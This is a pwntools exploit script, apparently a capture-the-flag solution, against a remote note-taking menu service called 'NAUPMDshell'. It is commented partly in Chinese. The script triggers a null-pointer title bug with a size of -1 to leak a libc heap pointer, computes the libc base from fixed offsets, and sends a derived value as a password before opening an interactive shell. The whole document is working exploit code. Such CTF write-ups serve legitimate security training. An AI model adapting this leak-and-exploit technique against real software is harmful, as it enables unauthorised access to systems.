from pwn import *

# r = process("./dist/share/chal")
r = remote("chals1", 40000)

r.sendlineafter(b"USER @ NAUPMDshell > ", b"1")             # create note
r.sendlineafter(b"Size > ", b"1296")                        # size = 1296
r.sendlineafter(b"Enter titles > ", b"ctf12345")            # title
r.sendlineafter(b"Description for 'ctf12345' > ", b"a")     # description

r.sendlineafter(b"USER @ NAUPMDshell > ", b"1")     # create note
r.sendlineafter(b"Size > ", b"-1")                  # titles => null 指標

prefix = r.recvuntil(b"Description for '")          # 原本是 title，現在 title 指向 unsorted bin chunk

leaklibc = u64(r.recv(6).ljust(8,b'\x00'))          # 接收 6 bytes 的位址資料，補 \0，轉成 Python 整數

# libc_path, libcbase = next(
#     (path, base) for path, base in r.libs().items() if "libc.so.6" in path
# )
# offset = leaklibc - libcbase        # 0x21ace0
# log.info("offset: "+hex(offset))

libcbase = leaklibc - 0x21ace0

# -----------------------------
r.sendlineafter(b'> ',b'a')

password = libcbase + 0x435d0

r.sendlineafter(b"USER @ NAUPMDshell > ", b'4')
r.sendlineafter(b'Input username > ', b'aaaabbbbccccdddd')
r.sendlineafter(b'Input password > ',str(password).encode())

r.interactive()